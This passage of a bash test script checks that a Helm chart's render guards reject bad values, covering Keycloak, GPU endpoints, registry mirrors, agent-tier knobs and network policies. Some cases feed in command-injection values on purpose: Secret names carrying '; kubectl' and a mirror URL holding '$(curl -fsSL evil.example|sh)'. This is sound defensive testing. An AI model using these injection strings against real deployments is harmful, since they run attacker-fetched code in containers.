#     off while Keycloak is on deletes the only database the CR can
#     reach — and nothing reports it, the Keycloak pods just stay
#     Pending on a connection error.
expect_fail "the identity tier without its database" \
  "data.keycloak.enabled=true requires data.postgres.enabled=true" \
  $(valid_flags) --set data.postgres.enabled=false

# 24. The service images have no chart default (the registry builds
#     them): a cleared image block renders an empty image reference, and
#     the pod stays in ErrImagePull with the values key nowhere in the
#     message.
expect_fail "a service with no image repository" \
  "services.backend.image.repository is required" \
  $(valid_flags) --set services.backend.image.repository=null

# 25. The OPEA tier needs its dependency-graph entry: the pre-install
#     dep-check validates the orchestrators' requirements against it,
#     and a missing entry silently disables that validation.
expect_fail "the OPEA tier with no dependency-graph entry" \
  "dependencyGraph.opea declares no node" \
  $(valid_flags) --set opea.enabled=true \
  --set opea.gpu.nodeHost=https://gpu.ci-render.local:444 \
  --set dependencyGraph.opea=null

# 26. Grafana without a datasource is a blank canvas: every dashboard
#     renders broken. The guard fires at render time instead.
expect_fail "Grafana with no storage component" \
  "observability.grafana.enabled=true requires at least one storage component" \
  $(valid_flags) --set observability.grafana.enabled=true \
  --set observability.logs.enabled=false $(tier_off_switches)

# 27. A convergence row with an EMPTY value: the row is the operator's
#     own, and an empty envVar renders an env entry the API server
#     rejects. The shared fixture's rows would override a values file
#     (--set beats -f), so the case drops them and supplies the whole
#     list through a file — which is how an overlay writes it anyway
#     (Helm replaces a list wholesale).
empty_row="$(mktemp)"
trap 'rm -f "${scalar_rows}" "${empty_row}"' EXIT
cat > "${empty_row}" <<'YAML'
data:
  keycloak:
    convergence:
      envSecrets:
        - envVar: KC_PROXY_CLIENT_SECRET
          secretName: keycloak-proxy-client-secret
          secretKey: KEYCLOAK_PROXY_CLIENT_SECRET
        - envVar: KC_DATAPREP_CLIENT_SECRET
          secretName: kc-dataprep-client-secret
          secretKey: KC_DATAPREP_CLIENT_SECRET
        - envVar: KC_GRAFANA_CLIENT_SECRET
          secretName: kc-grafana-client-secret
          secretKey: KEYCLOAK_GRAFANA_CLIENT_SECRET
        - envVar: GENIE_ADMIN_PASSWORD
          secretName: keycloak-convergence-credentials
          secretKey: GENIE_ADMIN_PASSWORD
        - envVar: EMAIL_PASSWORD
          secretName: keycloak-convergence-credentials
          secretKey: EMAIL_PASSWORD
        - envVar: ""
          secretName: foo
          secretKey: bar
YAML
expect_fail "a convergence envSecrets row with an empty value" \
  "envSecrets[5].envVar is empty" \
  $(valid_flags_except "convergence.envSecrets") -f "${empty_row}"

# 28. A GPU path with no endpoint: the external endpoint is nodeHost +
#     path, and a missing path renders an empty URL the orchestrator
#     dials — a release that installs cleanly and answers no request.
#     The docling path is NOT in this class: an empty docling endpoint
#     is the documented signal that dataprep uses its in-process
#     converter.
expect_fail "a GPU path with no endpoint" \
  "opea.gpu.paths.llm is required in the external GPU mode" \
  $(valid_flags) --set opea.enabled=true \
  --set opea.gpu.nodeHost=https://gpu.ci-render.local:444 \
  --set opea.gpu.paths.llm=null

# 29. The public host is `host` or `host:port` — nothing else. A third
#     colon segment flowed verbatim into the OIDC issuer, the CORS
#     origin and both CSP connect-src sets: a browser cannot dial it,
#     and the failure lands at the token exchange, far from the values
#     key the operator typed.
expect_fail "a public host with a third colon segment" \
  "carries more than one colon segment" \
  $(valid_flags) --set ingress.host=guard.example.org:8443:extra

# 30. The dependency graph's `deps` are a LIST of names. A mistyped
#     `--set` leaves a map behind (`deps: {deps: null}`), and the
#     pre-install hook's evaluator raises a TypeError on it — naming
#     neither the values key nor the node. The render must name both.
expect_fail "a dependency list that is not a list" \
  "dependencyGraph.services.backend must be a list of strings, got map" \
  $(valid_flags) --set-json 'dependencyGraph.services.backend.deps={"deps":null}'

# 31. The list's ELEMENTS are names too: a list carrying a number
#     reaches the hook's evaluator, which compares the element with a
#     string and fails on the comparison rather than on the shape.
expect_fail "a dependency list with a non-string element" \
  "dependencyGraph.services.backend must be a list of strings, got an element of type" \
  $(valid_flags) --set-json 'dependencyGraph.services.backend=["keycloak",5]'

# 31c. The clamd LISTENER port is fixed by the image (clamd.conf, which
#      the entrypoint honours no override for): a different number moves
#      the Service, the NetworkPolicy and the probes to a port nothing
#      listens on, and every scan times out. The render rejects it.
expect_fail "a clamav listener port the image cannot serve" \
  "services.clamav.port must be 3310" \
  $(valid_flags) --set services.clamav.port=3311

# 31b. The clamav probe port is DERIVED from the listener's port: a
#      probe on another port never goes Ready. The chart honours no
#      number here, so a value that contradicts the derivation is
#      rejected by name instead of being discarded in silence.
expect_fail "a clamav probe port that is not the listener's" \
  "services.clamav.probes.readiness.tcpSocket.port must equal services.clamav.port" \
  $(valid_flags) --set services.clamav.probes.readiness.tcpSocket.port=9999

# expect_render_lacks <label> <needle> <flags...>
expect_render_lacks() {
  local label="$1" needle="$2"
  shift 2
  local matches
  render_capture "$@"
  if [ "${GUARD_RC}" -ne 0 ]; then
    echo "FAIL: ${label} — the render FAILED:"
    printf '%s\n' "${GUARD_OUTPUT}" | head -6
    fails=$((fails + 1))
    return
  fi
  matches="$(printf '%s' "${GUARD_OUTPUT}" | grep -cF -- "${needle}")" || true
  # An empty count is a killed grep, not a clean zero: the guard fails
  # unless the count is EXACTLY 0.
  if [ "${matches:-X}" != "0" ]; then
    echo "FAIL: ${label} — the render still contains: ${needle}"
    fails=$((fails + 1))
    return
  fi
  echo "PASS: ${label} — rendered output does not carry the assertion"
}

# expect_render_lacks_all <label> <needle> [more-needles...] -- [flags...]
#   The plural sibling of expect_render_lacks: ONE render, every needle
#   checked against the whole output. The needles must be unique across
#   the render — each names one object's fact. One helm template instead
#   of one per needle: the flags are shared, only the assertions differ.
expect_render_lacks_all() {
  local label="$1"; shift
  local needles=()
  while [ "${1:-}" != "--" ]; do needles+=("$1"); shift; done
  shift
  local misses=0 needle count
  render_capture "$@"
  if [ "${GUARD_RC}" -ne 0 ]; then
    echo "FAIL: ${label} — the render FAILED:"
    printf '%s\n' "${GUARD_OUTPUT}" | head -6
    fails=$((fails + 1))
    return
  fi
  for needle in "${needles[@]}"; do
    count="$(printf '%s' "${GUARD_OUTPUT}" | grep -cF -- "${needle}")" || true
    # An empty count is a killed grep, not a clean zero: the guard fails
    # unless the count is EXACTLY 0.
    if [ "${count:-X}" != "0" ]; then
      echo "FAIL: ${label} — the render still contains: ${needle}"
      misses=1
    fi
  done
  if [ "${misses}" -eq 1 ]; then
    fails=$((fails + 1))
    return
  fi
  echo "PASS: ${label} — rendered output carries none of the assertions"
}

# 33. The data-deps gate covers every assertion's condition (runs
#     14-16 each found a shape the gate skipped): the assertions must
#     render — and be absent — in the shapes they name, or a future
#     re-narrowing lands green because no CI render exercises it.
expect_render_contains \
  "the admin Secret is asserted with convergence disabled" \
  'required_secrets="$required_secrets keycloak-admin-credentials"' \
  $(valid_flags) --set data.keycloak.convergence.enabled=false

expect_render_contains \
  "the pre-baked Gateway TLS Secret is asserted" \
  'required_secrets="$required_secrets edge-tls-guard-check"' \
  $(valid_flags) --set ingress.enabled=true --set ingress.tls.enabled=true --set ingress.tls.secretName=edge-tls-guard-check

expect_render_lacks \
  "no vllm assertion without a consumer (backend off)" \
  "vllm-api-key" \
  $(valid_flags) --set services.backend.enabled=false --set services.backend.translation.endpoint=https://gpu.guard.example.org:444/v1 \
  --set agent.enabled=false

# 33d. The legacy-only posture (#2385): the family gate ON with the tier
#      OFF — the family's chatqna/embedding/retriever/reranker render and
#      mount the GPU Secret through NON-optional secretKeyRefs, so the
#      data-deps test must require it. The requirement follows each
#      consumer's OWN two-switch gate (opeaGate), not the raw tier
#      switch — this render is the one a tier-keyed assertion misses.
expect_render_contains \
  "the GPU Secret is asserted in the legacy-only posture" \
  'required_secrets="$required_secrets vllm-api-key"' \
  $(valid_flags) --set opea.legacyQuery.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444

# 33e. dataprep is deliberately absent from the legacy-query membership
#      (#2376): it follows opea.enabled, so the family-only posture
#      renders no dataprep and its Secret is NOT asserted there. The
#      convergence tier is off so the fixture's own kc-dataprep
#      envSecrets row cannot mask the dataprep branch's absence.
expect_render_lacks \
  "no dataprep Secret in the family-only posture" \
  'required_secrets="$required_secrets kc-dataprep-client-secret"' \
  $(valid_flags) --set data.keycloak.convergence.enabled=false --set opea.legacyQuery.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444

# 33f. The tier-on posture keeps asserting dataprep's Secret from the
#      dataprep branch itself, not only through the convergence rows:
#      convergence off, tier on — the dataprep Deployment renders and
#      mounts it non-optionally.
expect_render_contains \
  "the dataprep Secret is asserted with the tier on (convergence off)" \
  'required_secrets="$required_secrets kc-dataprep-client-secret"' \
  $(valid_flags) --set data.keycloak.convergence.enabled=false --set opea.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444

# 33g. The agent-only posture (#2393) is folded into the agent tier's
#      complete-knob case below: it renders the SAME flag set this case
#      used, so the test-pod assertion rides that render instead of
#      spending a second full one.

# 33h. The OKF-only posture (#2393): okf.enabled renders okf-server and
#      the ragas sidecar, both mounting vllm-api-key non-optionally -
#      with the OPEA and agent tiers off and no translation endpoint.
expect_render_contains \
  "the GPU Secret is asserted in the OKF-only posture" \
  'required_secrets="$required_secrets vllm-api-key"' \
  $(valid_flags) --set okf.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444

# 34. An operator-supplied Secret name reaches the test pods' shell:
#     a value that is not a Kubernetes Secret name fails the RENDER
#     naming the values key, never the shell inside the pod. One case
#     per wrapped row — unwrapping any ONE of them must land a red
#     guard here, not a silent raw interpolation.
expect_fail "a Secret name that is not a Secret name (ingress.tls.secretName)" \
  "ingress.tls.secretName" \
  $(valid_flags) --set ingress.enabled=true --set ingress.tls.enabled=true --set 'ingress.tls.secretName=not a name; kubectl'

expect_fail "a Secret name that is not a Secret name (data.keycloak.db.secretName)" \
  "data.keycloak.db.secretName" \
  $(valid_flags) --set 'data.keycloak.db.secretName=bad name; kubectl'

expect_fail "a Secret name that is not a Secret name (bootstrapAdmin.userSecret)" \
  "data.keycloak.bootstrapAdmin.userSecret" \
  $(valid_flags) --set 'data.keycloak.bootstrapAdmin.userSecret=bad name; kubectl'

expect_fail "a convergence envSecrets row secretName that is not a Secret name" \
  "data.keycloak.convergence.envSecrets[0].secretName" \
  $(valid_flags) --set 'data.keycloak.convergence.envSecrets[0].secretName=bad name; kubectl'

expect_fail "a Secret name past the 253-character DNS-subdomain bound" \
  "is longer than the Kubernetes Secret-name bound" \
  $(valid_flags) --set ingress.enabled=true --set ingress.tls.enabled=true --set "ingress.tls.secretName=$(printf 'a%.0s' $(seq 1 63)).$(printf 'b%.0s' $(seq 1 63)).$(printf 'c%.0s' $(seq 1 63)).$(printf 'd%.0s' $(seq 1 63))"

expect_fail "a Secret name with a dot-label past the 63-character bound" \
  "carries a dot-label longer than the Kubernetes bound" \
  $(valid_flags) --set ingress.enabled=true --set ingress.tls.enabled=true --set "ingress.tls.secretName=a.$(printf 'b%.0s' $(seq 1 64)).c"

# The scheme-ful mirror must reach the init container's shell VERBATIM:
# expect_ok alone would pass a template that mangles the value in
# transit (a re-prefixed BASE, dropped quoting) — the needle pins the
# path (rendered 3x, one per tools-init consumer).
expect_render_contains \
  "a scheme-ful kubeletToolsMirror reaches the init shell verbatim" \
  'BASE="https://mirror.internal:8443"' \
  $(valid_flags) --set global.kubeletToolsMirror=https://mirror.internal:8443

expect_fail "a kubeletToolsMirror with a non-http scheme" \
  "kubeletToolsMirror" \
  $(valid_flags) --set 'global.kubeletToolsMirror=file://mirror.internal'

expect_fail "a kubeletToolsMirror with a scheme-position colon" \
  "kubeletToolsMirror" \
  $(valid_flags) --set 'global.kubeletToolsMirror=https:mirror.internal:8443'

# The delivery pins cover the documented grammar's full cross product
# (scheme? x port? x prefix?) — bare host; scheme-less with port,
# prefix, or both; scheme-ful without port or prefix (the default);
# scheme-ful with port; scheme-ful with prefix (the Nexus/Artifactory
# topology); and scheme-ful with both. Uppercase schemes are NOT in
# the grammar: busybox wget rejects them outright, so the schema
# rejects the value at render instead of letting a "passing" mirror
# fail every hook fetch after install. The schema cases in this block pin only
# the key name — helm's schema error embeds the whole pattern, so a
# clause-specific needle would pin the pattern TEXT and break on every
# refinement; the inputs are the discrimination.

expect_fail "an uppercase-scheme mirror is rejected at render (busybox wget parses lowercase schemes only)" \
  "kubeletToolsMirror" \
  $(valid_flags) --set 'global.kubeletToolsMirror=HTTPS://mirror.internal:8443'
expect_render_contains \
  "a scheme-less host:port mirror reaches the init shell verbatim" \
  'BASE="mirror.internal:8443"' \
  $(valid_flags) --set global.kubeletToolsMirror=mirror.internal:8443

expect_render_contains \
  "a bare-host mirror reaches the init shell verbatim" \
  'BASE="mirror.internal"' \
  $(valid_flags) --set global.kubeletToolsMirror=mirror.internal

expect_render_contains \
  "a scheme-less port+prefix mirror reaches the init shell verbatim" \
  'BASE="mirror.internal:8443/releases"' \
  $(valid_flags) --set global.kubeletToolsMirror=mirror.internal:8443/releases

expect_render_contains \
  "a scheme+port+prefix mirror reaches the init shell verbatim" \
  'BASE="https://mirror.internal:8443/releases"' \
  $(valid_flags) --set global.kubeletToolsMirror=https://mirror.internal:8443/releases

expect_render_contains \
  "the default mirror reaches the init shell" \
  'BASE="https://dl.k8s.io"' \
  $(valid_flags)

expect_render_contains \
  "a scheme-less multi-segment mirror reaches the init shell verbatim" \
  'BASE="mirror.internal/repository/k8s-releases"' \
  $(valid_flags) --set global.kubeletToolsMirror=mirror.internal/repository/k8s-releases

expect_render_contains \
  "a scheme-ful multi-segment mirror reaches the init shell verbatim" \
  'BASE="https://nexus.internal/repository/k8s-releases"' \
  $(valid_flags) --set global.kubeletToolsMirror=https://nexus.internal/repository/k8s-releases

expect_fail "a mirror with a trailing slash (it would double the appended path's slash)" \
  "kubeletToolsMirror" \
  $(valid_flags) --set 'global.kubeletToolsMirror=mirror.internal/releases/'

# The global block is CLOSED (additionalProperties: false) and fully
# typed: a typo'd key is rejected NAMING the key (the pre-closure
# behavior was nil-accept — `imagePullSecret` for `imagePullSecrets`,
# read from 13 sites, silently dropped every pull credential and every
# pod ImagePullBackOff'd in the cluster with no schema error), a
# mistyped row shape is rejected naming the path, and every legitimate
# key renders. The needles pin the KEY NAME only, like the mirror
# cases above: helm's schema-error WORDING is version-specific (local
# helm renders "additional properties 'X' not allowed", CI's
# helm-kubectl:3.16.0 "Additional property X is not allowed" — caught
# by chart:lint after passing locally), so a phrasing needle pins a
# helm version instead of the contract.
expect_fail "a typo'd global key is rejected, naming the key" \
  "imagePullSecret" \
  $(valid_flags) '--set=global.imagePullSecret=[{"name":"x"}]'

expect_fail "a scalar imagePullSecrets row is rejected, naming the path" \
  "imagePullSecrets" \
  $(valid_flags) '--set=global.imagePullSecrets[0]=mysecret'

expect_fail "an out-of-enum global.imagePullPolicy is rejected" \
  "imagePullPolicy" \
  $(valid_flags) --set global.imagePullPolicy=Whenever

expect_render_contains "all six global keys render together" \
  "name: my-pull-secret" \
  $(valid_flags) \
  --set global.imageRegistry=reg.example.com \
  --set global.imagePullSecrets[0].name=my-pull-secret \
  --set global.toolingArch=arm64 \
  --set global.toolingImageRegistry=toolreg.example.com \
  --set global.kubeletToolsMirror=mirror.example.com:8443/nexus \
  --set global.imagePullPolicy=Always

expect_fail "a mirror with an out-of-range port (a one-digit typo must fail the render, not the init container)" \
  "kubeletToolsMirror" \
  $(valid_flags) --set 'global.kubeletToolsMirror=https://mirror.internal:84430'

# 34b. The two global tooling keys are interpolated into the tools-init
#      container's shell: the values schema constrains them to the URL /
#      architecture shapes, so a shell-bearing value is rejected by the
#      render instead of executed by the init container.
expect_fail "a kubeletToolsMirror carrying shell metacharacters" \
  "kubeletToolsMirror" \
  $(valid_flags) --set 'global.kubeletToolsMirror=https://dl.k8s.io$(curl -fsSL evil.example|sh)'

expect_fail "a toolingArch outside the download URL's vocabulary" \
  "toolingArch" \
  $(valid_flags) --set global.toolingArch=x86_64

# 30b. The chart's declared Kubernetes range: the pipeline renders
#      against 1.33 (the low bound) and the laptop cluster runs 1.37
#      (the high bound). A version outside the range must be refused
#      BY NAME — a chart that stopped declaring kubeVersion renders
#      everywhere, and the range stops being a contract.
expect_kube_version_rejected "a Kubernetes version below the declared range" \
  "1.32.0" \
  $(valid_flags)

expect_kube_version_rejected "a Kubernetes version above the declared range" \
  "1.38.0" \
  $(valid_flags)

# 31. An ArangoDB member with NO cpu request is the pathology #1606
#     recorded: the member runs on the node's leftovers, its exec probes
#     miss their window and the pod flaps NotReady while the database
#     answers. An override that clears the resources block fails by
#     name instead of silently reproducing the defect.
expect_fail "an arango member with no cpu request" \
  "data.arangodb.resources" \
  $(valid_flags) --set data.arangodb.resources=null

#     A zero request is no request either (the string "0" is truthy, so
#     the presence guard alone would pass it). The --set path yields a
#     NUMBER zero, which the presence guard already rejects; the file
#     forces the STRING "0" the guard's second check exists for.
zero_cpu="$(mktemp)"
trap 'rm -f "${scalar_rows}" "${empty_row}" "${zero_cpu}"' EXIT
cat > "${zero_cpu}" <<'YAML'
data:
  arangodb:
    resources:
      requests:
        cpu: "0"
YAML
expect_fail "a zero arango cpu request" \
  "must be greater than zero" \
  $(valid_flags) -f "${zero_cpu}"

#     A sub-second probe timeout is a typo, not a budget (the schema
#     floors the key at 1; this catches whatever reaches the template).
expect_fail "a sub-second arango probe timeout" \
  "probeTimeoutSeconds" \
  $(valid_flags) --set data.arangodb.probeTimeoutSeconds=0

#     The member workload block itself must reach the CR — BOTH halves,
#     pinned INSIDE the ArangoDeployment document (a render-global
#     needle would be blind: `cpu: 500m` also matches the frontend and
#     keycloak blocks elsewhere in the render, so a define that stopped
#     rendering its resources half would leave every global needle
#     green). The resources half is the #1606 fix; the probes half is
#     the second one. No request → pod flaps; no probe override → 2s
#     upstream timeout returns.
expect_doc_contains_all "the arango member workload block reaches the CR" \
  ArangoDeployment \
  "resources:" \
  "requests:" \
  "cpu: 500m" \
  "livenessProbeSpec:" \
  "readinessProbeSpec:" \
  "startupProbeSpec:" \
  "timeoutSeconds: 10" \
  -- $(valid_flags)

#     The cluster-mode include sites (agents, dbservers, coordinators)
#     share the define the single case pins — but a future edit could
#     delete a call site while keeping the define, so one positive
#     cluster render is pinned too.
expect_doc_contains_all "the cluster-mode members carry the workload block" \
  ArangoDeployment \
  "readinessProbeSpec:" \
  "cpu: 500m" \
  -- $(valid_flags) --set data.arangodb.mode=cluster

# 31b. The backend dials public HTTPS APIs directly (weather = the
#      visible casualty: api.open-meteo.com sits behind a DNS
#      round-robin pool no /32 pin can cover). The 80/443 egress rule
#      must render into the BACKEND NetworkPolicy specifically — the
#      doc-scoped selector names it, because the render carries one
#      NetworkPolicy per service and the document-repository crawler
#      rule already puts port 443 in a different one.
expect_doc_contains_all "the backend's external HTTPS egress reaches its own policy" \
  "NetworkPolicy:backend" \
  "port: 80" \
  "port: 443" \
  -- $(valid_flags)

# 32. The OpenAPI document must reach the BACKEND: "/api-docs.json" is
#     its own path element, so the PathPrefix rules on "/api-docs" do
#     not cover it and the request falls through to the SPA catch-all
#     (the edge answered it with the app's index.html).
expect_route_match "the OpenAPI document is routed to the backend" \
  "/api-docs.json" \
  $(valid_flags)

# 33. The agent tier's dependency guard: the run surface's port assembly
#     requires the document repository (AGENT_DOCREPO_URL), and the tier
#     is not in the pre-install dependency hook's namespace — so the
#     render refuses BY NAME instead of installing cleanly and failing
#     every document tool call at runtime with a connection error.
expect_fail "the agent tier without its document repository" \
  "the agent's port assembly requires the document repository" \
  $(valid_flags) --set agent.enabled=true --set services.documentRepository.enabled=false

# 34. The tier's HA posture (ADR-018 R1): the admission lane is a
#     store-backed GLOBAL bound (ADR-017 D7 - one slot pool in the
#     agent's own database, shared by every replica), so the old
#     single-replica enforcement is gone: TWO replicas render (the
#     values default, the schema floor) behind a PodDisruptionBudget
#     whose minAvailable is the resolved count minus one, and a
#     single-replica value is what the schema refuses by name now.
expect_ok "the agent tier with its two-replica posture" \
  $(valid_flags) --set agent.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444
expect_render_contains "the agent tier's PDB reads the replica arithmetic" \
  "minAvailable: 1" \
  $(valid_flags) --set agent.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444
# 34b. The agent's GPU peer must be NAMEABLE (issue #2454): a
#      NetworkPolicy cannot express a hostname, so a DNS node host with
#      no allowed CIDRs would render a rule admitting EVERY destination
#      on the port - the agent's policy refuses the render instead. The
#      OPEA tier's own rules keep the shared helper's approximation, so
#      the case drops the CI fixture's allowed CIDRs to reach the
#      agent's guard.
expect_fail "the agent's GPU peer that cannot be named" \
  "cannot be named as a CIDR" \
  $(valid_flags_except 'allowedCIDRs') --set agent.enabled=true --set opea.gpu.nodeHost=https://gpu.guard.example.org:444

expect_fail "the agent tier pinned below the two-replica floor" \
  "minimum: got 1, want 2" \
  $(valid_flags) --set agent.enabled=true --set agent.server.replicas=1

# 34b. The tier's mandatory knobs (issue #2348): the ten budget knobs the
#      run surface reads fail-closed (a run against a deployment missing
#      one answers 503 naming it) are REQUIRED once the tier is on - and
#      the tier renders without them, so an operator discovers them from
#      the 503 instead of from the install. The render must refuse BY
#      NAME before anything installs. The deployment's DECLARED CORPUS
#      (AGENT_AUTHORIZED_GRAPHS) is not one of them: the chart derives
#      it from the retriever's corpus graph, the way Compose derives it
#      from ARANGO_GRAPH_NAME.
#
#      The knobs the operator sets under agent.server.env are the rows
#      the guard must see: the case with NINE of ten set proves the
#      guard reads the operator's rows and names ONLY the missing one.
expect_fail "the agent tier without its mandatory knobs" \
  "AGENT_RUN_MAX_STEPS, AGENT_RUN_MAX_MODEL_CALLS, AGENT_RUN_MAX_TOOL_CALLS, AGENT_RUN_MAX_TOTAL_TOKENS, AGENT_RUN_MAX_EVIDENCE_BYTES, AGENT_RUN_MAX_WALL_CLOCK_SECONDS, AGENT_TOOL_TIMEOUT_MS, AGENT_TOOL_MAX_RESULTS, AGENT_TOOL_MAX_RESULT_BYTES, AGENT_VERDICT_JUDGE_TIMEOUT_MS." \
  $(valid_flags) --set agent.server.env=null

expect_fail "the agent tier with nine of its ten mandatory knobs names only the missing one" \
  "mandatory agent knobs are not set (agent.server.env): AGENT_VERDICT_JUDGE_TIMEOUT_MS." \
  $(valid_flags) --set agent.server.env.AGENT_VERDICT_JUDGE_TIMEOUT_MS=""

#      The declared corpus (AGENT_AUTHORIZED_GRAPHS) is DERIVED from the
#      retriever's corpus graph, but an operator's row wins the merge — so
#      an emptied row must refuse at RENDER, like the ten budget knobs
#      do: an empty corpus declares no graph and every run is refused at
#      runtime instead, which is the later and weaker refusal.
expect_fail "the agent tier with an emptied declared corpus" \
  "AGENT_AUTHORIZED_GRAPHS to an empty value" \
  $(valid_flags) --set agent.server.env.AGENT_AUTHORIZED_GRAPHS=""

#     The same render carries the test-pod half (#2393): agent.enabled
#     mounts vllm-api-key through NON-optional secretKeyRefs while the
#     OPEA tier is off and no translation endpoint is named, so the
#     required-Secret assertion must be present - the gate reads the
#     tier's own switch, not the OPEA gate.
expect_render_contains_all "the agent tier with its complete knob set renders and asserts its GPU Secret" \
  'required_secrets="$required_secrets vllm-api-key"' \
  -- \
  $(valid_flags) --set agent.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444

# 34d. The runtime the deployment serves (ADR agentic-018 R5): ONE value
#      carries the runtime id AND the image suffix, and there is NO default
#      when the tier is served - a deployment that names no runtime serves
#      the base loop in silence, on any image. The render refuses the
#      ABSENCE, refuses a DISSONANT pair (an id and a suffix naming two
#      different runtimes), and refuses an operator row that contradicts the
#      value (the operator's rows merge LAST, so a leftover row would
#      silently replace the row the value renders).
expect_fail "the agent tier without a runtime" \
  "agent.runtime.id is required when the agent tier is served" \
  $(valid_flags) --set agent.runtime.id=""

expect_fail "the agent tier with a dissonant runtime pair" \
  "agent.runtime names a dissonant pair" \
  $(valid_flags) --set agent.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444 \
  --set agent.runtime.id=deep-agents --set agent.runtime.imageTagSuffix=-pydantic-ai

expect_fail "the agent tier with a harness id on the base image" \
  "agent.runtime names a dissonant pair" \
  $(valid_flags) --set agent.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444 \
  --set agent.runtime.id=pydantic-ai

# 34d-2. The probe split and the runtime row, pinned on ONE render of the
#      base pair, BY COUNT: readiness judges the runtime (/ready, exactly
#      one) and liveness and startup judge the process (/health, exactly
#      two) — a presence check would pass a render that moved /ready onto
#      a sibling probe (re-arming the crash loop a configuration refusal
#      used to ride), so the counts are what catch a single-probe revert.
#      The case's render also IS the base-pair acceptance (a failed render
#      fails the case before any needle is counted), so no separate
#      expect_ok rides beside it. The row assertion keeps the chart
#      rendering AGENT_RUNTIME_ID from the value (the parity gate no
#      longer compares the literal: after the mayDiffer move, no other
#      gate reads the rendered row).
expect_doc_contains_all "the agent tier's probes split and the runtime row renders" \
  "Deployment:agentservice" \
  "1:path: /ready" \
  "2:path: /health" \
  "1:name: AGENT_RUNTIME_ID" \
  "1:value: custom-minimal-loop" \
  -- $(valid_flags) --set agent.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444 \
  --set agent.runtime.id=custom-minimal-loop

expect_fail "the agent tier with a contradicting operator runtime row" \
  "agent.server.env sets AGENT_RUNTIME_ID" \
  $(valid_flags) --set agent.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444 \
  --set agent.runtime.id=custom-minimal-loop --set agent.server.env.AGENT_RUNTIME_ID=deep-agents

expect_ok "the agent tier with a variant runtime pair renders" \
  $(valid_flags) --set agent.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444 \
  --set agent.runtime.id=deep-agents --set agent.runtime.imageTagSuffix=-deep-agents

# 34e. The backend translation leg's knobs (issue #2353 — the #2348 class,
#      one service over): the two REQUIRED agentic translation knobs are
#      read fail-closed by the backend leg; a deployment missing one
#      skips answer translation (the answer stays English) with an ERROR
#      log line as the only signal. The render refuses BY NAME. The
#      second case proves the guard reads the operator's rows: ten rows
#      of eleven would name only the missing one — here, one of two.
expect_fail "the agent tier without the backend translation knobs" \
  "agentic translation knobs are not set (services.backend.env): AGENT_TRANSLATION_MAX_TOKENS, AGENT_TRANSLATION_MAX_CALLS." \
  $(valid_flags) --set services.backend.env.AGENT_TRANSLATION_MAX_TOKENS="" \
  --set services.backend.env.AGENT_TRANSLATION_MAX_CALLS=""

expect_fail "the agent tier with one backend translation knob names only the missing one" \
  "agentic translation knobs are not set (services.backend.env): AGENT_TRANSLATION_MAX_CALLS." \
  $(valid_flags) --set services.backend.env.AGENT_TRANSLATION_MAX_CALLS=""

# 34c. The web-search sub-tier (issue #2349) is the AGENT tier's: the
#      adapter is fail-closed (the query passes the pii-service, only the
#      redacted text reaches the meta-search), the catalog entry it needs
#      rides the agent's tool-catalog ConfigMap, and the searxng/pii pair
#      it dials are the agent template's own workloads. A sub-tier switched
#      on without its parent renders a pii-service and a searxng an agent
#      that does not exist would never call - the half-wired declaration
#      the tier's own guards exist to prevent. The render refuses BY NAME.
expect_fail "the web-search tier without the agent tier" \
  "agent.webSearch.enabled is true but agent.enabled is not" \
  $(valid_flags) --set agent.webSearch.enabled=true $(tier_off_switches)

# 34c-bis. The ANSWERING-PATH refusal (#3127 Phase 1, ADR agentic-018 R3):
#      the legacy family is retired, so a deployment that switches the
#      agent tier off has NO answering path at all - the chart would ship
#      that posture GREEN (the defect the ADR names: "today an agent off
#      with no legacy renders green with no chat path"). The render
#      refuses it instead.
expect_fail "the agent tier off with the legacy family retired" \
  "agent off, legacy retired" \
  $(valid_flags) --set agent.enabled=false

# 34d. The sub-tier ON renders the whole delivery TOGETHER (the issue's
#      "never a half-wired declaration"): the searxng workload, the
#      pii-service (the deployment gate widens to the union with the
#      web-search flag - the chart mirror of the ansible
#      PII_SERVICE_ENABLED derivation), the agent's egress rows and the
#      catalog entry the loader honours only when the web source is
#      declared. ONE render carries all four assertions (the flags are
#      shared, only the needles differ).
expect_render_contains_all "the web-search tier renders the whole delivery" \
  'image: "searxng/searxng:' \
  "name: test-genieai-umbrella-pii-service" \
  "value: http://searxng:8080" \
  '"name":"web_search"' \
  -- \
  $(valid_flags) --set agent.enabled=true --set agent.webSearch.enabled=true --set opea.gpu.nodeHost=https://gpu.ci-render.local:444

# 35. The Victoria extraArgs guards (genieai-common.victoriaExtraArgs,
#     shared by the VLSingle / VMSingle / VTSingle templates): the range
#     would stringify any scalar soup into a flag the binary does not
#     know and the pod crashloops on it. Three inputs, three named
#     render failures.
#     a) the escape hatch spelled through --set without escaping the
#        dot: helm merges `fs.disableMmap=false` as a NESTED MAP and the
#        range would render `-fs=map[disableMmap:false]`;
expect_fail "a nested-map extraArgs value (the unescaped --set trap)" \
  "must be a scalar: a nested map or list renders a bogus flag" \
  $(valid_flags) --set 'observability.logs.extraArgs.fs.disableMmap=false'
#     b) clearing the knob with `={}` lands as {"0": ""} — a range over
#        it would render `-0=`;
expect_fail "an extraArgs cleared through --set {}" \
  "must be a map of flag name to string value" \
  $(valid_flags) --set 'observability.logs.extraArgs={}'
#     c) an empty string value renders `-flag=`, which names no flag
#        (through the logs tier: enabled by default, so this fixture —
#        which turns no tier on — still reaches the template).
expect_fail "an empty extraArgs value" \
  "is empty: every flag renders as -<key>=<value>" \
  $(valid_flags) --set 'observability.logs.extraArgs.x='

# 36. The legacy-query membership's data home (opea.legacyQuery.components,
#     #2376) carries three hook guards (pre-install-dependency-check.yaml):
#     a component must name a dependencyGraph.opea node (dead data
#     otherwise), dataprep must never be listed (it follows opea.enabled —
#     the two-switch model), and enabling the gate with an empty list would
#     enable nothing. The cross-checks fire regardless of the tier switches,
#     so the fixtures stay minimal.
#     a) a component no graph node declares:
